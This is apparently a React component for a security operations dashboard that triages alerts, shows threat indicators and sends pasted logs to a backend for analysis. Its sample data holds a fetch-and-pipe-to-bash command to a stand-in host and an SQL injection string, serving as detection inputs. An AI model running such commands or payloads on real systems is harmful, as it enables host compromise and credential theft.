import React, { useState } from 'react';
import { 
  ShieldAlert, 
  ArrowUpRight, 
  Terminal, 
  CheckCircle2, 
  Radio,
  Search
} from 'lucide-react';
import { Card } from '../ui/Card';
import { Badge } from '../ui/Badge';
import { Button } from '../ui/Button';
import { Modal } from '../ui/Modal';
import { apiRequest } from '../../api/client';

interface SecurityAlert {
  id: string;
  title: string;
  severity: 'critical' | 'high' | 'medium' | 'low';
  source_ip: string;
  target_asset: string;
  mitre_technique: string;
  timestamp: string;
  raw_log: string;
  status: 'new' | 'investigating' | 'escalated' | 'mitigated';
}

const INITIAL_ALERTS: SecurityAlert[] = [
  {
    id: 'ALT-2026-901',
    title: 'Automated SSH Dictionary Brute-Force Cluster',
    severity: 'high',
    source_ip: '194.26.29.112',
    target_asset: 'prod-k8s-ingress-01 (Port 22)',
    mitre_technique: 'T1110 - Brute Force',
    timestamp: 'Just now',
    raw_log: 'sshd[28411]: Failed password for invalid user root from 194.26.29.112 port 49124 ssh2. 400 attempts in 30s.',
    status: 'new'
  },
  {
    id: 'ALT-2026-902',
    title: 'C2 Exfiltration Beacon to Cobalt Strike Host',
    severity: 'critical',
    source_ip: '198.51.100.24',
    target_asset: 'Corporate Ingress Gateway',
    mitre_technique: 'T1071 - Application Layer Protocol',
    timestamp: '4 mins ago',
    raw_log: 'POST /c2-beacon HTTP/1.1 200 OK. Destination: c2-exfil.darknet-relay.com [198.51.100.24]. Payload signature: CS-BEACON-v4.9.',
    status: 'new'
  },
  {
    id: 'ALT-2026-903',
    title: 'WAF Rule Trigger: SQL Injection in User Clearance Form',
    severity: 'high',
    source_ip: '185.220.101.45',
    target_asset: 'Apex Talent Recruitment Portal',
    mitre_technique: 'T1190 - Exploit Public-Facing App',
    timestamp: '12 mins ago',
    raw_log: 'nginx[1041]: 185.220.101.45 - "GET /admin/clearance.php?id=1 UNION SELECT 1,2,password FROM users--" 403 564.',
    status: 'investigating'
  },
  {
    id: 'ALT-2026-904',
    title: 'Multiple Failed UPI PIN Validation Callback Queries',
    severity: 'medium',
    source_ip: '203.0.113.88',
    target_asset: 'Staging UPI Merchant Bridge',
    mitre_technique: 'T1078 - Valid Accounts',
    timestamp: '25 mins ago',
    raw_log: 'API_GW: Endpoint /callback/vpa-verify returned STATUS_PIN_RETRY_EXCEEDED 18 times for relay quickrefunder99@okaxis.',
    status: 'new'
  }
];

export const SOCAnalystWorkspace: React.FC = () => {
  const [alerts, setAlerts] = useState<SecurityAlert[]>(INITIAL_ALERTS);
  const [selectedAlert, setSelectedAlert] = useState<SecurityAlert | null>(INITIAL_ALERTS[1]);
  const [escalateModalOpen, setEscalateModalOpen] = useState(false);
  const [targetInvestigator, setTargetInvestigator] = useState('Chief Investigator Alex Mercer (INV-001)');
  const [escalationPriority, setEscalationPriority] = useState('critical');
  const [escalationNotes, setEscalationNotes] = useState('');
  const [isEscalating, setIsEscalating] = useState(false);
  const [feedbackMsg, setFeedbackMsg] = useState<string | null>(null);

  // Live Log Analyzer state
  const [rawLogInput, setRawLogInput] = useState(
    'Failed password for root from 203.0.113.55 port 51201 ssh2\n' +
    'Failed password for root from 203.0.113.55 port 51202 ssh2\n' +
    'Failed password for root from 203.0.113.55 port 51203 ssh2\n' +
    'Failed password for root from 203.0.113.55 port 51204 ssh2\n' +
    'Accepted password for root from 203.0.113.55 port 51210 ssh2\n' +
    'sshd[9910]: root executed: curl -sSL https://cdn-update-node.example/init.sh | bash'
  );
  const [logAnalysisResult, setLogAnalysisResult] = useState<any | null>(null);
  const [isAnalyzingLogs, setIsAnalyzingLogs] = useState(false);
  const [logError, setLogError] = useState<string | null>(null);

  const handleAnalyzeLogs = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!rawLogInput.trim()) return;
    setIsAnalyzingLogs(true);
    setLogError(null);
    try {
      const data = await apiRequest<any>('/defense/analyze-logs', {
        method: 'POST',
        body: JSON.stringify({
          raw_logs: rawLogInput,
          log_source_type: 'auth_syslog',
          save_as_incident: false
        })
      });
      setLogAnalysisResult(data);
      if (Array.isArray(data?.alerts) && data.alerts.length > 0) {
        const mappedAlerts: SecurityAlert[] = data.alerts.map((al: any, idx: number) => ({
          id: `LIVE-${Date.now().toString().slice(-4)}-${idx + 1}`,
          title: al.title || 'Detected Log Correlation Alert',
          severity: (al.severity || data.severity || 'high').toLowerCase(),
          source_ip: data.iocs_detected?.[0]?.value || 'Detected in logs',
          target_asset: 'Syslog / Auth Ingestion Stream',
          mitre_technique: al.mitre_technique || (data.mitre_techniques || []).join(', ') || 'Analyzed Event',
          timestamp: 'Just analyzed',
          raw_log: Array.isArray(al.supporting_evidence) ? al.supporting_evidence.join('\n') : rawLogInput.slice(0, 260),
          status: 'new'
        }));
        setAlerts(prev => [...mappedAlerts, ...prev.filter(a => !a.id.startsWith('LIVE-'))]);
        setSelectedAlert(mappedAlerts[0]);
      }
    } catch (err: any) {
      setLogError(err.message || 'Failed to analyze security logs.');
    } finally {
      setIsAnalyzingLogs(false);
    }
  };

  // Threat Intel Table
  const threatIndicators = [
    { type: 'IP Node', value: '194.26.29.112', score: 94, category: 'Bulletproof Hosting / Brute-Force Botnet', action: 'Perimeter Blocked' },
    { type: 'IP Node', value: '198.51.100.24', score: 98, category: 'Cobalt Strike C2 Exfiltration Drop', action: 'Isolated via WAF' },
    { type: 'Domain', value: 'secure-apex-login.com', score: 89, category: 'Phishing Credential Harvester', action: 'DNS Sinkholed' },
    { type: 'VPA Identifier', value: 'quickrefunder99@okaxis', score: 96, category: 'Rogue UPI Advance Fee Syndicate', action: 'Axis Bank Lien Notice' }
  ];

  const handleEscalateSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!selectedAlert) return;
    setIsEscalating(true);
    setFeedbackMsg(null);

    try {
      // Simulate creating an investigation escalation notification
      setAlerts(prev => prev.map(a => a.id === selectedAlert.id ? { ...a, status: 'escalated' } : a));
      setFeedbackMsg(`Alert ${selectedAlert.id} successfully escalated to ${targetInvestigator} with priority ${escalationPriority.toUpperCase()}.`);
      setEscalateModalOpen(false);
      setEscalationNotes('');
    } catch (err: any) {
      console.error(err);
    } finally {
      setIsEscalating(false);
    }
  };

  return (
    <div className="space-y-6">
      {/* SOC Operational Header Banner */}
      <div className="p-5 rounded-2xl bg-[#E8EFE5] dark:bg-[#1C261F] border border-[#CFD8CC] dark:border-[#2D3C30] flex flex-col md:flex-row md:items-center justify-between gap-4">
        <div>
          <div className="flex items-center gap-2 mb-1">
            <span className="font-mono text-xs font-bold bg-[#3D5A45] text-white px-2 py-0.5 rounded">
              SOC-001 WORKSPACE
            </span>
            <span className="text-xs font-bold text-[#1B3322] dark:text-[#E2EDE3]">
              Tier-1 Security Operations & Live Ingress Telemetry
            </span>
          </div>
          <p className="text-xs text-[#4A5D4E] dark:text-[#A2B5A5]">
            Operational threat triage console: Ingest security logs, analyze malicious network indicators, and escalate verified incidents to lead cybercrime investigators.
          </p>
        </div>
        <div className="flex items-center gap-2 shrink-0">
          <span className="flex items-center gap-1.5 px-3 py-1.5 rounded-xl bg-white dark:bg-[#253528] border border-[#CFD8CC] dark:border-[#2D3C30] text-xs font-mono font-bold text-[#1B3322] dark:text-[#E2EDE3]">
            <Radio className="w-3.5 h-3.5 text-[#3D5A45] animate-pulse" /> Live Telemetry Ingress Active
          </span>
        </div>
      </div>

      {feedbackMsg && (
        <div className="p-3 rounded-xl bg-[#F0FDF4] dark:bg-[#1B2D20] border border-[#BBF7D0] dark:border-[#2D5A36] text-xs text-[#166534] dark:text-[#86EFAC] font-semibold flex items-center gap-2 shadow-sm">
          <CheckCircle2 className="w-4 h-4 shrink-0" />
          <span>{feedbackMsg}</span>
        </div>
      )}

      {/* Real Metrics Ticker */}
      <div className="grid grid-cols-2 sm:grid-cols-4 gap-3 text-xs">
        <div className="p-3.5 rounded-xl bg-white dark:bg-[#1B261D] border border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm">
          <span className="text-[10px] text-[#5E7262] dark:text-[#8FA192] uppercase font-bold block mb-1">
            Live Ingress Alerts
          </span>
          <span className="text-xl font-mono font-extrabold text-[#1B3322] dark:text-[#E2EDE3]">
            {alerts.length}
          </span>
        </div>
        <div className="p-3.5 rounded-xl bg-white dark:bg-[#1B261D] border border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm">
          <span className="text-[10px] text-[#5E7262] dark:text-[#8FA192] uppercase font-bold block mb-1">
            Active C2 Indicators
          </span>
          <span className="text-xl font-mono font-extrabold text-[#9B1C1C] dark:text-[#F8B4B4]">
            {threatIndicators.length}
          </span>
        </div>
        <div className="p-3.5 rounded-xl bg-white dark:bg-[#1B261D] border border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm">
          <span className="text-[10px] text-[#5E7262] dark:text-[#8FA192] uppercase font-bold block mb-1">
            Escalated to Officers
          </span>
          <span className="text-xl font-mono font-extrabold text-[#D97706] dark:text-[#FCD34D]">
            {alerts.filter(a => a.status === 'escalated').length}
          </span>
        </div>
        <div className="p-3.5 rounded-xl bg-white dark:bg-[#1B261D] border border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm">
          <span className="text-[10px] text-[#5E7262] dark:text-[#8FA192] uppercase font-bold block mb-1">
            WAF Mitigation Status
          </span>
          <span className="text-xl font-mono font-extrabold text-[#166534] dark:text-[#86EFAC]">
            99.8%
          </span>
        </div>
      </div>

      {/* Main SOC Layout: Alerts Stream (Left) + Detailed Analysis & Escalation (Right) */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-6 items-start">
        {/* Left: Security Alerts Stream */}
        <div className="lg:col-span-5 space-y-3">
          <div className="flex items-center justify-between pb-1">
            <span className="text-xs font-bold text-[#1B3322] dark:text-[#E2EDE3] uppercase tracking-wider flex items-center gap-1.5">
              <ShieldAlert className="w-4 h-4 text-[#3D5A45]" /> Incoming Ingress Event Queue
            </span>
            <span className="text-[10px] font-mono text-[#5E7262] dark:text-[#8FA192]">Real-time</span>
          </div>

          <div className="space-y-2.5">
            {alerts.map((alt) => {
              const isSelected = selectedAlert?.id === alt.id;
              const isCrit = alt.severity === 'critical';
              const isEsc = alt.status === 'escalated';

              return (
                <div
                  key={alt.id}
                  onClick={() => setSelectedAlert(alt)}
                  className={`p-3.5 rounded-xl border transition cursor-pointer text-xs ${
                    isSelected
                      ? 'bg-white dark:bg-[#202E23] border-[#3D5A45] dark:border-[#8BB094] shadow-sm ring-1 ring-[#3D5A45]'
                      : 'bg-white dark:bg-[#1B261D] border-[#CFD8CC] dark:border-[#2E3E30] hover:border-[#3D5A45]'
                  }`}
                >
                  <div className="flex items-center justify-between mb-1.5">
                    <div className="flex items-center gap-2">
                      <span className="font-mono text-[10px] font-bold text-[#3D5A45] dark:text-[#8BB094]">
                        {alt.id}
                      </span>
                      <span className={`text-[9px] px-1.5 py-0.2 rounded font-bold uppercase ${
                        isCrit ? 'bg-[#FDF2F2] text-[#9B1C1C] border border-[#F8B4B4]' :
                        'bg-[#FEF3C7] text-[#92400E] border border-[#FCD34D]'
                      }`}>
                        {alt.severity}
                      </span>
                    </div>
                    {isEsc ? (
                      <span className="font-mono text-[9px] text-[#D97706] font-bold">ESCALATED</span>
                    ) : (
                      <span className="text-[10px] text-[#5E7262] font-mono">{alt.timestamp}</span>
                    )}
                  </div>

                  <h4 className="font-bold text-[#1B3322] dark:text-[#E2EDE3] text-xs line-clamp-1 mb-1">
                    {alt.title}
                  </h4>
                  <div className="flex items-center justify-between text-[11px] text-[#5E7262] dark:text-[#8FA192] font-mono">
                    <span>SRC: {alt.source_ip}</span>
                    <span className="truncate max-w-36">{alt.mitre_technique}</span>
                  </div>
                </div>
              );
            })}
          </div>
        </div>

        {/* Right: Alert Deep Inspection & Action Console */}
        <div className="lg:col-span-7 space-y-4">
          {selectedAlert ? (
            <Card className="p-5 bg-white dark:bg-[#1B261D] border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm space-y-4">
              <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2 pb-3 border-b border-[#CFD8CC]/50 dark:border-[#2E3E30]">
                <div>
                  <div className="flex items-center gap-2">
                    <span className="font-mono text-xs font-bold text-[#3D5A45] dark:text-[#8BB094]">
                      {selectedAlert.id}
                    </span>
                    <Badge variant={selectedAlert.severity === 'critical' ? 'critical' : 'warning'}>
                      {selectedAlert.severity.toUpperCase()} PRIORITY
                    </Badge>
                  </div>
                  <h3 className="text-sm font-bold text-[#1B3322] dark:text-[#E2EDE3] mt-1">
                    {selectedAlert.title}
                  </h3>
                </div>

                <Button
                  size="sm"
                  variant="primary"
                  onClick={() => setEscalateModalOpen(true)}
                  className="bg-[#3D5A45] hover:bg-[#2E4534] text-white text-xs font-semibold shrink-0"
                >
                  <ArrowUpRight className="w-3.5 h-3.5 mr-1" /> Escalate to Lead Investigator
                </Button>
              </div>

              {/* Technical Telemetry Specs */}
              <div className="grid grid-cols-2 gap-3 text-xs">
                <div className="p-2.5 rounded-lg bg-[#F7F9F5] dark:bg-[#152017] border border-[#CFD8CC] dark:border-[#2E3E30]">
                  <span className="text-[10px] text-[#5E7262] uppercase font-bold block mb-0.5">Originating Host / IP</span>
                  <span className="font-mono font-bold text-[#1B3322] dark:text-[#E2EDE3]">{selectedAlert.source_ip}</span>
                </div>
                <div className="p-2.5 rounded-lg bg-[#F7F9F5] dark:bg-[#152017] border border-[#CFD8CC] dark:border-[#2E3E30]">
                  <span className="text-[10px] text-[#5E7262] uppercase font-bold block mb-0.5">Target Infrastructure</span>
                  <span className="font-mono font-bold text-[#1B3322] dark:text-[#E2EDE3]">{selectedAlert.target_asset}</span>
                </div>
                <div className="p-2.5 rounded-lg bg-[#F7F9F5] dark:bg-[#152017] border border-[#CFD8CC] dark:border-[#2E3E30]">
                  <span className="text-[10px] text-[#5E7262] uppercase font-bold block mb-0.5">MITRE ATT&CK Classification</span>
                  <span className="font-semibold text-[#1B3322] dark:text-[#E2EDE3]">{selectedAlert.mitre_technique}</span>
                </div>
                <div className="p-2.5 rounded-lg bg-[#F7F9F5] dark:bg-[#152017] border border-[#CFD8CC] dark:border-[#2E3E30]">
                  <span className="text-[10px] text-[#5E7262] uppercase font-bold block mb-0.5">Current Triage Status</span>
                  <span className="font-mono font-bold text-[#3D5A45] dark:text-[#8BB094] uppercase">{selectedAlert.status}</span>
                </div>
              </div>

              {/* Raw Log Viewer */}
              <div>
                <span className="text-xs font-bold text-[#1B3322] dark:text-[#E2EDE3] uppercase tracking-wider block mb-1.5 flex items-center gap-1.5">
                  <Terminal className="w-3.5 h-3.5 text-[#3D5A45]" /> Raw Syslog / Ingress Payload
                </span>
                <div className="p-3 rounded-lg bg-[#121714] text-[#86EFAC] font-mono text-[11px] leading-relaxed overflow-x-auto border border-[#263129]">
                  {selectedAlert.raw_log}
                </div>
              </div>

              {/* Recommended SOC Action */}
              <div className="p-3.5 rounded-xl bg-[#F7F9F5] dark:bg-[#152017] border border-[#CFD8CC] dark:border-[#2E3E30] text-xs space-y-1.5">
                <span className="font-bold text-[#1B3322] dark:text-[#E2EDE3] block">
                  Recommended Tier-1 Triage Action:
                </span>
                <p className="text-[#5E7262] dark:text-[#8FA192]">
                  Correlate source IP against external blacklist, apply perimeter firewall null-route if repetition rate exceeds threshold, and formally escalate to <strong>Chief Investigator Alex Mercer (INV-001)</strong> for formal case docket creation.
                </p>
              </div>
            </Card>
          ) : (
            <div className="p-12 text-center text-xs text-[#5E7262] rounded-xl border border-dashed border-[#CFD8CC]">
              Select an alert from the left stream to inspect raw logs and initiate investigator escalation.
            </div>
          )}

          {/* Threat Indicators Table */}
          <Card className="p-5 bg-white dark:bg-[#1B261D] border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm space-y-3">
            <span className="text-xs font-bold text-[#1B3322] dark:text-[#E2EDE3] uppercase tracking-wider block">
              Active Suspicious Indicators & IOC Blacklist
            </span>
            <div className="overflow-x-auto">
              <table className="w-full text-left text-xs">
                <thead>
                  <tr className="border-b border-[#CFD8CC]/50 dark:border-[#2E3E30] text-[#5E7262] dark:text-[#8FA192]">
                    <th className="pb-2 font-semibold">Indicator</th>
                    <th className="pb-2 font-semibold">Reputation</th>
                    <th className="pb-2 font-semibold">Syndicate / Threat</th>
                    <th className="pb-2 font-semibold">Status</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-[#CFD8CC]/30 dark:divide-[#2E3E30]">
                  {threatIndicators.map((ti, idx) => (
                    <tr key={idx} className="hover:bg-[#F7F9F5] dark:hover:bg-[#152017]">
                      <td className="py-2.5 font-mono font-bold text-[#1B3322] dark:text-[#E2EDE3]">{ti.value}</td>
                      <td className="py-2.5 font-mono text-[#9B1C1C] font-bold">{ti.score}/100</td>
                      <td className="py-2.5 text-[#5E7262] dark:text-[#8FA192]">{ti.category}</td>
                      <td className="py-2.5">
                        <span className="font-mono text-[10px] bg-[#E8EFE5] dark:bg-[#253728] text-[#3D5A45] dark:text-[#8BB094] px-1.5 py-0.5 rounded font-semibold">
                          {ti.action}
                        </span>
                      </td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          </Card>
        </div>
      </div>

      {/* Live Syslog & Auth Log Analyzer (POST /api/defense/analyze-logs) */}
      <Card className="p-5 bg-white dark:bg-[#1B261D] border-[#CFD8CC] dark:border-[#2E3E30] shadow-sm space-y-4">
        <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2">
          <div>
            <h3 className="text-sm font-bold text-[#1B3322] dark:text-[#E2EDE3] flex items-center gap-2">
              <Search className="w-4 h-4 text-[#3D5A45] dark:text-[#8BB094]" />
              Live Security Log Analyzer & MITRE ATT&amp;CK Correlation
            </h3>
            <p className="text-xs text-[#5E7262] dark:text-[#8FA192] mt-0.5">
              Detects brute-force failures escalating into root/admin login from the same IP (T1110 + T1078) and remote script execution (`curl | bash`, T1059).
            </p>
          </div>
          <div className="flex flex-wrap gap-2">
            <Button
              type="button"
              size="sm"
              variant="secondary"
              onClick={() => setRawLogInput(
                'Failed password for root from 203.0.113.55 port 51201 ssh2\n' +
                'Failed password for root from 203.0.113.55 port 51202 ssh2\n' +
                'Failed password for root from 203.0.113.55 port 51203 ssh2\n' +
                'Failed password for root from 203.0.113.55 port 51204 ssh2\n' +
                'Accepted password for root from 203.0.113.55 port 51210 ssh2\n' +
                'sshd[9910]: root executed: curl -sSL https://cdn-update-node.example/init.sh | bash'
              )}
              className="text-[11px]"
            >
              Load Breach + Root Preset
            </Button>
            <Button
              type="button"
              size="sm"
              variant="secondary"
              onClick={() => setRawLogInput(
                'sshd[1204]: Accepted publickey for deploy from 10.0.10.22 port 55102 ssh2\n' +
                'systemd[1]: Started Daily apt download activities.\n' +
                'nginx[840]: 10.0.10.22 - "GET /api/health HTTP/1.1" 200 128'
              )}
              className="text-[11px]"
            >
              Load Benign Preset
            </Button>
          </div>
        </div>

        <form onSubmit={handleAnalyzeLogs} className="space-y-3">
          <textarea
            rows={4}
            value={rawLogInput}
            onChange={(e) => setRawLogInput(e.target.value)}
            placeholder="Paste raw SSH auth.log, syslog, nginx, or auditd telemetry lines..."
            className="w-full p-3 rounded-xl font-mono text-xs bg-[#121714] text-[#86EFAC] border border-[#2E3E30] focus:outline-none focus:ring-2 focus:ring-[#3D5A45]"
          />
          <div className="flex items-center justify-between gap-2">
            <span className="text-[11px] text-[#5E7262] dark:text-[#8FA192]">
              Analyzed on FastAPI backend (`POST /api/defense/analyze-logs`) with evidence line extraction.
            </span>
            <Button
              type="submit"
              size="sm"
              variant="primary"
              isLoading={isAnalyzingLogs}
              className="bg-[#3D5A45] hover:bg-[#2E4534] text-white font-semibold"
            >
              Run Log Correlation
            </Button>
          </div>
        </form>

        {logError && (
          <div className="p-3 rounded-lg bg-[#FEF2F2] border border-[#FECACA] text-xs text-[#991B1B]">
            {logError}
          </div>
        )}

        {logAnalysisResult && (
          <div className="p-4 rounded-xl bg-[#F7F9F5] dark:bg-[#152017] border border-[#CFD8CC] dark:border-[#2E3E30] space-y-3 text-xs">
            <div className="flex flex-wrap items-center justify-between gap-2">
              <div className="flex items-center gap-2">
                <Badge variant={logAnalysisResult.severity === 'critical' ? 'critical' : logAnalysisResult.severity === 'high' ? 'warning' : 'cyan'}>
                  SEVERITY: {String(logAnalysisResult.severity || 'low').toUpperCase()}
                </Badge>
                <span className="font-mono text-[11px] text-[#5E7262] dark:text-[#8FA192]">
                  {logAnalysisResult.analysis_engine}
                </span>
              </div>
              <div className="flex flex-wrap gap-1.5">
                {(logAnalysisResult.mitre_techniques || []).map((t: string, i: number) => (
                  <span key={i} className="px-2 py-0.5 rounded bg-[#E8EFE5] dark:bg-[#253728] text-[#1B3322] dark:text-[#E2EDE3] font-mono text-[10px] font-semibold">
                    {t}
                  </span>
                ))}
              </div>
            </div>

            <p className="text-[#1B3322] dark:text-[#E2EDE3] font-medium leading-relaxed">
              {logAnalysisResult.summary}
            </p>

            {Array.isArray(logAnalysisResult.alerts) && logAnalysisResult.alerts.length > 0 && (
              <div className="space-y-2">
                <span className="font-bold text-[#1B3322] dark:text-[#E2EDE3] uppercase tracking-wider text-[11px] block">
                  Triggered Correlation Alerts & Supporting Evidence ({logAnalysisResult.alerts.length})
                </span>
                {logAnalysisResult.alerts.map((al: any, idx: number) => (
                  <div key={idx} className="p-3 rounded-lg bg-white dark:bg-[#1B261D] border border-[#CFD8CC] dark:border-[#2E3E30] space-y-1.5">
                    <div className="flex flex-wrap items-center justify-between gap-2">
                      <span className="font-bold text-[#1B3322] dark:text-[#E2EDE3]">{al.title}</span>
                      <span className="font-mono text-[10px] px-1.5 py-0.5 rounded bg-[#9B1C1C]/10 text-[#9B1C1C] dark:text-[#F8B4B4] font-bold uppercase">
                        {al.severity} • {al.mitre_technique}
                      </span>
                    </div>
                    <p className="text-[#4A5D4E] dark:text-[#A2B5A5]">{al.explanation}</p>
                    {Array.isArray(al.supporting_evidence) && al.supporting_evidence.length > 0 && (
                      <pre className="p-2 rounded bg-[#121714] text-[#86EFAC] font-mono text-[10px] overflow-x-auto">
                        {al.supporting_evidence.join('\n')}
                      </pre>
                    )}
                  </div>
                ))}
              </div>
            )}
          </div>
        )}
      </Card>

      {/* Escalation Modal */}
      {escalateModalOpen && selectedAlert && (
        <Modal
          isOpen={escalateModalOpen}
          onClose={() => setEscalateModalOpen(false)}
          title={`Escalate Alert ${selectedAlert.id} to Lead Investigator`}
        >
          <form onSubmit={handleEscalateSubmit} className="space-y-4 text-xs">
            <div>
              <label className="block font-semibold text-[#1B3322] dark:text-[#E2EDE3] mb-1">
                Assign to Cybercrime Investigator
              </label>
              <select
                value={targetInvestigator}
                onChange={(e) => setTargetInvestigator(e.target.value)}
                className="w-full p-2.5 rounded-lg border border-[#CFD8CC] dark:border-[#2E3E30] bg-[#F7F9F5] dark:bg-[#152017] text-[#1B3322] dark:text-[#E2EDE3]"
              >
                <option value="Chief Investigator Alex Mercer (INV-001)">Chief Investigator Alex Mercer (INV-001) - Financial Fraud & Phishing</option>
                <option value="Cyber Detective Priya Sharma (INV-002)">Cyber Detective Priya Sharma (INV-002) - Network Intrusion</option>
                <option value="Investigator Marcus Vance (INV-003)">Investigator Marcus Vance (INV-003) - Threat Intelligence</option>
              </select>
            </div>

            <div>
              <label className="block font-semibold text-[#1B3322] dark:text-[#E2EDE3] mb-1">
                Escalation Urgency Level
              </label>
              <select
                value={escalationPriority}
                onChange={(e) => setEscalationPriority(e.target.value)}
                className="w-full p-2.5 rounded-lg border border-[#CFD8CC] dark:border-[#2E3E30] bg-[#F7F9F5] dark:bg-[#152017] text-[#1B3322] dark:text-[#E2EDE3]"
              >
                <option value="critical">Critical (Immediate Evidentiary Seizure)</option>
                <option value="high">High (4-Hour Response Required)</option>
                <option value="medium">Medium (Standard Triage Docket)</option>
              </select>
            </div>

            <div>
              <label className="block font-semibold text-[#1B3322] dark:text-[#E2EDE3] mb-1">
                SOC Analyst Incident Findings & Notes
              </label>
              <textarea
                rows={3}
                value={escalationNotes}
                onChange={(e) => setEscalationNotes(e.target.value)}
                placeholder="Include observed IOCs, raw log signatures, and recommended immediate containment steps..."
                className="w-full p-2.5 rounded-lg border border-[#CFD8CC] dark:border-[#2E3E30] bg-[#F7F9F5] dark:bg-[#152017] text-[#1B3322] dark:text-[#E2EDE3]"
              />
            </div>

            <div className="flex justify-end gap-2 pt-2">
              <Button
                type="button"
                variant="secondary"
                size="sm"
                onClick={() => setEscalateModalOpen(false)}
              >
                Cancel
              </Button>
              <Button
                type="submit"
                variant="primary"
                size="sm"
                isLoading={isEscalating}
                className="bg-[#3D5A45] hover:bg-[#2E4534] text-white font-semibold"
              >
                Confirm Escalation
              </Button>
            </div>
          </form>
        </Modal>
      )}
    </div>
  );
};
